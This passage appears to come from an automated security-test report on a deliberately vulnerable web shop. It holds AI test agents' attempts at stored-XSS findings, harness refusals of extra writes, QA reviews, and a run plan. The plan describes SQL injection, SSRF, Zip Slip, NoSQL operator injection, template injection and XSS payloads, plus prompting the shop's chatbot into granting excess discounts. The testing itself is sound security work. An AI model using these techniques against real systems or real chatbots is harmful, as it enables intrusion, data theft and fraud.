QA interpretation from review 1. Step 7 (observed). server.ts shows the PUT /api/Products/:id authorization line is commented out, indicating the route lacks an isAuthorized() check, supporting reachability of unauthenticated writes but not proving payload storage or rendering.
QA interpretation from review 1. Step 3 (open). The refusal for naming record 60 directly references an alternate permitted path (role-less request or change plan) that was never attempted, leaving the stored-payload write untested within this variant's budget.
QA interpretation from review 2. Step 3 (observed). PUT to an existing/self-created product id (60) is refused by harness write-scoping control (VER-010/VER-014) regardless of role.
QA interpretation from review 2. Step 9 (observed). Retrying the same PUT without any role still refused for the same reason, confirming the restriction applies independent of identity, not merely an overlooked role combination.
QA interpretation from review 2. Step 7 (observed). Source shows PUT /api/Products/:id authorization middleware commented out, establishing the target-side vulnerability condition exists, but this does not bypass the harness's own write-scoping control blocking the proof route.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-025"></a>
<details>
<summary>T-025: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Other observations** (not verified)

```text
Own test record: created with POST /api/Feedbacks, declared in server.ts, a request outside this finding's file (VER-008).
Own test record: created with POST /api/Feedbacks, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/about, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:90 registers this page for a component of frontend/src/app/about/about.component.ts
Derived request: POST /api/Feedbacks, resolved from the source for the write the agent sends or names. Reason: server.ts:432 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Questions returned to the test agent within the existing limits.
QA interpretation from review 1. Step 5 (open). Correct arithmetic answer '175' to captcha '7*5*5' was rejected with 401 Wrong answer, raising doubt about whether the failure is a genuine blocked prerequisite or a request-format issue.
QA interpretation from review 1. Step 7 (observed). Harness refused a third feedback-write attempt as the finding's single-use test record action, preventing further correction of the captcha submission format.

Both captcha attempts computed the correct arithmetic answer (7*5*5=175, 9*4+10=46) yet the server returned 401 'Wrong answer'. This suggests a format/type mismatch (e.g. answer sent as string vs expected number, or stale captchaId) rather than a genuine inability to pass the captcha gate. The test stopped after two failures without diagnosing the mismatch, so the 'prerequisite not met' conclusion may reflect a request-formatting error rather than a true blocked route.
Follow-up question: Can the test confirm whether captchaAnswer must be submitted as a numeric type (not string) or whether there is a timing window between fetching the captcha and submitting the answer that caused the mismatch, before concluding the write path is unreachable?

Only one payload submission strategy (string captchaAnswer) was tried across both captcha fetch/submit cycles before the harness refused further attempts as a single-use write action. No variation in answer encoding was attempted.
Follow-up question: If a corrected captcha submission (e.g. numeric answer type) succeeds in storing the feedback, would a browser_check against GET /#/about then be performed to observe the marker executing, as required by the proof contract?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-026"></a>
<details>
<summary>T-026: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-025 sent POST /api/Feedbacks, answered 401; T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201.

**Test agent's explanation** (not proof)

```text
Attempted to create a feedback record containing the XSS payload with the required marker via POST /api/Feedbacks, using freshly fetched captcha id/answer pairs (unauthenticated and as account-1). All attempts (steps 3,5,7,9) were rejected with 401 'Wrong answer to CAPTCHA', despite using the exact captchaId/answer pair from the immediately preceding GET /rest/captcha response. The controller's one-write-per-finding limit was then reached, preventing further retries. No feedback record carrying the marker was ever successfully stored, so the administration page (or feedback dialog) could not be checked via browser_check for execution of the payload. Without a stored record, there is no page to verify the innerHTML-sanitizer-bypass sink against, so the stored-XSS claim cannot be confirmed or refuted for this target/session.
```

**Other observations** (not verified)

```text
Three fresh captcha GET/POST pairs (steps 2-3, 4-5, 6-7/9) all failed with 'Wrong answer to CAPTCHA', suggesting either a session-binding issue between captcha fetch and feedback POST under this test harness, or an anti-automation control not further explorable within the one-write budget.
No successful write meant browser_check against the administration page or feedback dialog was not meaningful, since no stored payload existed to observe.
Own test record: created with POST /api/Feedbacks, declared in server.ts, a request outside this finding's file (VER-008).
Own test record: created with POST /api/Feedbacks, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/administration, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:80 registers this page for a component of frontend/src/app/administration/administration.component.ts
Derived request: POST /api/Feedbacks, resolved from the source for the write the agent sends or names. Reason: server.ts:432 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). First unauthenticated feedback POST with freshly-fetched captcha answer rejected as wrong CAPTCHA.
QA interpretation from review 1. Step 5 (observed). Second unauthenticated feedback POST, again with freshly-fetched captcha answer, rejected identically.
QA interpretation from review 1. Step 7 (open). Attempt as account-1 refused by controller as an already-attempted write (VER-008), leaving the stored-XSS payload never placed and the admin page never browser_checked.
QA interpretation from review 2. Step 3 (observed). First feedback POST using freshly fetched captchaId/answer was rejected with 401 Wrong answer to CAPTCHA, despite using the exact pair returned by the preceding GET.
QA interpretation from review 2. Step 7 (open). account-1 identity's captcha-paired feedback POST also failed; whether session cookies were consistently carried between the captcha GET and feedback POST was never confirmed, leaving the root cause unresolved.
QA interpretation from review 2. Step 9 (observed). Retry reused the same already-exhausted captchaId/answer pair and was refused purely due to the one-write attempt budget, adding no new diagnostic information.

The captcha-verification failures (steps 3,5,7) were never diagnosed for session/cookie-continuity before the write-budget was exhausted. Step 9 simply repeated the already-failed captchaId/answer pair from step 6 rather than fetching a fresh captcha with verified cookie continuity for account-1, so it only hit the attempt-budget refusal instead of producing new information. It remains unknown whether GET /rest/captcha and POST /api/Feedbacks shared the same session for account-1, which would explain the rejections as an artifact rather than a true mismatch.
Follow-up question: Can a single fresh GET /rest/captcha followed immediately by POST /api/Feedbacks be issued within the same account-1 session, verifying cookies persist between the two calls, to determine whether captcha failures were a session-continuity artifact rather than a genuine prerequisite failure?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-074"></a>
<details>
<summary>T-074: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
The lastLoginIp claim is set from the 'true-client-ip' request header in routes/saveLoginIp.ts, and when the httpHeaderXssChallenge is not enabled, the value is passed through security.sanitizeSecure(), which recursively applies sanitize-html until a fixed point is reached (lib/insecurity.ts:61-66). This recursive sanitization is specifically designed to defeat nested/mutated markup tricks (e.g. removing one stripped tag leaving a working one), so the standard bypass approach suggested for stored-payload findings would not work here even if reachable. More importantly, the http_request tool available in this session has no parameter to set a custom request header (only path/params/json/form/role), so there is no way to place attacker content into the 'true-client-ip' header that the route reads. Without that capability, the attacker-controlled input path into the JWT claim cannot be exercised at all in this run, so neither storing a payload in the claim nor rendering the last-login-ip page with a malicious claim can be tested. This is a missing capability/prerequisite, not a negative security result.
```

**Other observations** (not verified)

```text
routes/saveLoginIp.ts reads req.headers['true-client-ip'] and, when the header-XSS challenge is disabled, sanitizes it recursively with sanitizeSecure() before storing it as lastLoginIp on the user record
The available http_request tool cannot set custom headers, so the only documented attacker-controlled input for this claim cannot be supplied in this session
No alternate route/form was found that lets a client set true-client-ip or lastLoginIp directly
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). saveLoginIp.ts reads the true-client-ip header and, when the httpHeaderXssChallenge is not active, passes it through security.sanitizeSecure before storing it as lastLoginIp.
QA interpretation from review 1. Step 4 (observed). sanitizeSecure recursively applies sanitize-html until a fixed point, defeating standard nested/mutated markup bypass tricks for this input path.
QA interpretation from review 1. Step 1 (open). The available http_request tool lacks a parameter to set a custom request header, so the true-client-ip header needed to place a payload into the lastLoginIp claim cannot be exercised in this run.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-133"></a>
<details>
<summary>T-133: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Source search confirms POST /api/Challenges and /api/Challenges/:id are protected by security.denyAll(), establishing no attacker-controlled write path to challenge description data exists via the API.
QA interpretation from review 1. Step 2 (observed). ChallengeModel data is populated from static datacreator.ts at startup, not from any exposed mutation route, supporting the conclusion that runtime attacker modification of descriptions is not reachable.
```

</details>

<a id="run-plan"></a>

## Appendix: run plan

Made by the model before the first test. It set the order and gave each test agent a starting point; it is not evidence.

Test critical unauthenticated SQLi/RCE/SSRF/traversal findings first for fast, high-impact confirmation, then work through NoSQLi and IDOR clusters (basket, user, review, address, passkey) grouped by shared account/data preparation, then authorization-missing and information-exposure findings, and finish with XSS and low-confidence/no-clear-write-path findings (T-074, T-133) that are hardest to confirm in this run.

Shared preparation:

- Two regular accounts signed in (account-1, account-2), account-2 seeded with a non-empty basket, at least one basket item, and an address, ids noted for use as attacker-supplied path/body parameters.: T-003, T-053, T-035, T-079
- Account-1 and account-2 each hold at least one product review; ids and authorship noted.: T-040, T-084, T-117
- Anonymous/unauthenticated access to /encryptionkeys and /support/logs directory indexes to obtain a real file name before fetching content.: T-044, T-061, T-106
- Account-1 authenticated with bearer token for calls to /api/Users, /api/Complaints, /rest/user/authentication-details; account-2's id noted from the listing.: T-047, T-055, T-098, T-116
- Confirm and retain anonymous write access to PUT /api/Products/:id on one existing product id, reused for price, description and XSS checks.: T-032, T-065, T-066, T-093, T-027

| Finding | Approach | Needs | After |
| --- | --- | --- | --- |
| T-004 SQL injection in login authentication query — routes/login.ts:34 | As unauthenticated, POST /rest/user/login with email set to a quote-breaking payload (e.g. ' OR 1=1-- ) and any password. Observe whether response returns a valid JWT for an existing user without correct credentials. | - | - |
| T-005 SQL injection in product search query — routes/search.ts:23 | As unauthenticated, GET /rest/products/search with q containing a UNION SELECT payload targeting the users table. Observe whether response includes extraneous columns such as emails/hashes not part of product schema. | - | - |
| T-011 Code execution — routes/userProfile.ts:65 | As account-1, POST /profile setting username to a #{7*7} style expression, then GET /profile. Observe whether rendered page shows 49 or server errors indicating eval execution. | usernameXssChallenge enabled | - |
| T-041 Input compiled as template source — routes/userProfile.ts:90 | Reusing account-1 session from T-011, set username via POST /profile to a pug injection payload distinct from eval (e.g. template directive), then GET /profile. Observe rendered output for injected markup/code execution beyond the eval result. | - | T-011 |
| T-050 Server-side request forgery — routes/profileImageUrlUpload.ts:24 | As account-1, POST /profile/image/url with imageUrl pointing to [callback listener URL]. Observe whether the listener receives an inbound request, confirming server-side fetch of attacker-chosen URL. | callback listener URL reachable from target | - |
| T-031 Zip Slip path traversal in complaint file upload — routes/fileUpload.ts:34 | As unauthenticated, POST /file-upload with a zip containing an entry named with ../ traversal pointing outside uploads/complaints (e.g. to overwrite a marker file). Observe whether marker file is altered or a file appears outside the target directory. | fileupload challenge flag enabled; marker file placed at a traversal target | - |
| T-043 Template layout option enables arbitrary file read | As account-1, POST /dataerasure with body.layout set to an absolute path of a known server file (e.g. marker file) not in the denylist. Observe whether response includes that file's content. | marker file at a known server path | - |
| T-052 Request-controlled expression evaluated by notevil — routes/b2bOrder.ts:23 | As account-1 with bearer token, POST /b2b/v2/orders with orderLinesData containing a notevil expression attempting to call outside the sandbox (e.g. process access) or a long-running loop. Observe response time near 2000ms timeout or any sandbox-escape output as evidence. | rceChallenge or rceOccupyChallenge enabled | - |
| T-038 NoSQL $where injection in product review — routes/showProductReviews.ts:36 | As unauthenticated, GET /rest/products/:id/reviews with id set to a $where-breaking payload (quote-closing plus always-true or sleep expression). Observe unexpected result set size or measurable delay. | noSqlCommandChallenge enabled | - |
| T-039 NoSQL $where injection in order tracking — routes/trackOrder.ts:18 | As unauthenticated, GET /rest/track-order/:id with id set to a quote-breaking $where payload. Observe whether response returns multiple/other orders instead of a not-found result. | reflectedXssChallenge enabled | - |
| T-108 Order tracking returns orders without caller binding — routes/trackOrder.ts:18 | Using the same crafted id from T-039, check whether the returned order belongs to account-2 (a seeded order not owned by requester). Confirms IDOR via the same injection. | - | T-039 |
| T-040 Review update accepts operator objects — routes/updateProductReviews.ts:18 | As account-1 with bearer token, PATCH /rest/products/reviews with body id={"$ne":-1} and a new message. Observe whether multiple reviews (including account-2's) are overwritten with the message. | more than one stored review, including one by account-2 | - |
| T-084 NoSQL operator injection in review like handler | As account-1 with bearer token, POST /rest/products/reviews (like) with body id={"$ne":-1}. Observe whether likesCount increments on reviews other than the intended one, including account-2's. | multiple stored reviews | - |
| T-117 Any user can edit any product review — routes/updateProductReviews.ts:18 | As account-1, PATCH /rest/products/reviews with the literal id of a review authored by account-2 and a new message. Observe whether account-2's review content is overwritten. | a review authored by account-2 | - |
| T-003 Missing basket ownership checks across basket routes | As account-1, GET /rest/basket/:id using account-2's basket id. Observe whether account-2's basket and products are returned instead of an authorization error. | account-2 signed in with a non-empty basket | - |
| T-053 Basket item creation bypasses ownership check | As account-1, POST /api/BasketItems with a raw body containing duplicate BasketId keys, first set to account-1's basket and last to account-2's basket id. Observe whether the item is saved into account-2's basket. | account-2 signed in with a basket id known | T-003 |
| T-035 Basket item update without ownership check — routes/basketItems.ts:68 | As account-1, PUT /api/BasketItems/:id using the id of an item belonging to account-2, changing quantity. Observe whether account-2's item quantity changes. | account-2 has a basket item whose id is known | T-003 |
| T-079 Address update not scoped to owner — server.ts:480 | As account-1, PUT /api/Addresss/:id using the id of an address owned by account-2, changing a field. Observe whether account-2's address record is altered. | account-2 has an address whose id is known | - |
| T-054 Passkey registration overwrites another user's — routes/passkey.ts:142 | As account-1, call GET login-options for account-2's email to learn account-2's credentialID, then POST /rest/passkey/register-verify with an attestation using that credentialID. Observe whether account-2's passkey publicKey is replaced, then attempt sign-in as account-2. | account-2 has a registered passkey; ability to control attestation credential id | - |
| T-047 User list readable by any authenticated user — server.ts:393 | As account-1 (non-admin), GET /api/Users and GET /api/Complaints. Observe whether the response includes account-2's and other users' full records/complaints rather than just account-1's own. | - | - |
| T-055 Any authenticated user can read any user record by ID — server.ts:395 | Using account-1's token, GET /api/Users/:id with account-2's id from the T-047 listing. Observe whether account-2's record is returned. | - | T-047 |
| T-098 Authentication-details endpoint exposes all — routes/authenticatedUsers.ts:25 | As account-1 (non-admin), GET /rest/user/authentication-details. Observe whether response includes every user's record rather than only account-1's own. | - | T-047 |
| T-116 User list exposed to any authenticated caller — server.ts:638 | As account-1 (non-admin), confirm the same GET /rest/user/authentication-details response includes last login times for all users, corroborating T-098's exposure. | - | T-098 |
| T-107 Order history bound to vowel-masked email — routes/orderHistory.ts:17 | Register account-1 with an email that is a vowel-variant of account-2's seeded email (e.g. jam@ vs jim@), then GET /rest/order-history as account-1. Observe whether account-2's orders, addresses and payment ids appear. | account-2 has existing orders; ability to register a vowel-variant email as account-1 | - |
| T-118 Recycle records readable by id without authentication — server.ts:418 | As unauthenticated, GET /api/Recycles/:id using an id created by account-2 via POST /api/Recycles. Observe whether the record is returned without authentication. | a recycle record created by account-2 with known id | - |
| T-044 Key and log directories served without filtering — routes/keyServer.ts:14 | As unauthenticated, GET the /encryptionkeys directory index then GET /encryptionkeys/:file for a listed name. Observe whether file content (e.g. key material) is returned. | - | - |
| T-061 Log and encryption key files served without authentication — server.ts:306 | As unauthenticated, GET /support/logs/:file for a file name found via directory listing. Observe whether log content is returned without any authentication prompt. | - | T-044 |
| T-106 Unauthenticated listing and serving of logs and keys — server.ts:304 | Confirm the same /support/logs behavior as T-061 by checking the directory index itself is servable anonymously, corroborating unauthenticated listing plus file serving. | - | T-061 |
| T-100 Unauthenticated application configuration — routes/appConfiguration.ts:15 | As unauthenticated, GET /rest/admin/application-configuration. Observe whether the full config object (minus llmApiUrl) is returned without requiring admin-1 credentials. | - | - |
| T-101 Unauthenticated memories listing includes user records — routes/memory.ts:24 | As unauthenticated, GET /rest/memories. Observe whether response includes joined user records with fields like email or password hash. | at least one memory exists, created by account-1 or account-2 | - |
| T-032 Product update endpoint lacks authentication — server.ts:538 | As unauthenticated, PUT /api/Products/:id with a changed description on an existing product. Observe whether the update succeeds without any auth token. | existing product id | - |
| T-065 Product update endpoint lacks authorization | Confirm the same anonymous PUT /api/Products/:id success from T-032 also applies via PUT /api/Hints/:id on an existing hint, changing its text. | existing hint id | T-032 |
| T-066 Product update route lacks authorization and field allow-list — server.ts:538 | Using the write from T-032, change the product price field via the same anonymous PUT /api/Products/:id and confirm price update persists, showing lack of field allow-list. | - | T-032 |
| T-093 Product description stored without sanitization — models/product.ts:61 | Using the anonymous write access confirmed in T-032, set a product description to a script payload via PUT /api/Products/:id. Then load the search results page as a browser and observe whether the script executes. | restfulXssChallenge enabled | T-032 |
| T-027 Stored XSS — search-result.component.ts:113 | Reuse the script-payload product description from T-093; reload GET /#/search as a fresh browser session and observe whether the injected script runs in the product grid, confirming stored XSS rendering. | - | T-093 |
| T-120 Any authenticated user can create products — server.ts:399 | As account-1 (non-admin), POST /api/Products with chosen name, price and description. Observe whether a new catalog product is created without admin role. | - | - |
| T-067 Sensitive REST route registered without authentication — server.ts:679 | As unauthenticated, POST /rest/web3/submitKey with a sample value. Observe the response; confirm whether it only returns a message/marks a challenge versus discloses or changes user data. | - | - |
| T-122 Chatbot coupon tool lacks server-side discount limits — routes/chat.ts:185 | As account-1, POST /rest/chat with messages steering the assistant to call the coupon tool with a discount above 10 percent. Observe whether a coupon code with the elevated discount is returned. | chatbot/LLM endpoint reachable | - |
| T-028 DOM XSS — search-result.component.ts:146 | In proof browser, navigate to /#/search?q= with an HTML payload in q. Observe whether the payload renders as markup (e.g. an injected element) in the search heading rather than as literal text. | proof browser | - |
| T-029 Order id rendered as trusted HTML — track-result.component.ts:49 | In proof browser, navigate to GET /rest/track-order/:id tracking page with id set to a script/HTML payload for a non-matching order. Observe whether the orderId is echoed unencoded and rendered as markup. | proof browser | - |
| T-074 DOM XSS — last-login-ip.component.ts:40 | Inspect the JWT lastLoginIp claim content (requires locating the server route that sets it, not confirmed reachable); if a markup value can be placed in that claim, load the last-login-ip page as account-1 and observe whether it renders as markup. | a way to set attacker-controlled content into the lastLoginIp claim (not established in this run) | - |
| T-025 Stored DOM XSS from feedback comment rendered — about.component.ts:120 | As unauthenticated, POST /api/Feedbacks with a comment containing a script/HTML payload. Then load the About page in a proof browser and observe whether the payload executes or renders as markup in the gallery. | - | - |
| T-026 Stored XSS — administration.component.ts:92 | Reuse the feedback payload from T-025 (or register an email with markup); then load the administration page as admin-1 in the proof browser and observe whether the script executes in the admin session. | admin-1 signed in | T-025 |
| T-133 Challenge description trusted as HTML on score — score-board.component.ts:103 | Check whether any tested finding (e.g. T-122 or admin actions) provides a path to alter challenge description data; if none is found, this cannot be exercised and should be noted as not testable in this run. | an attacker write path to challenge descriptions, not established in this run | - |
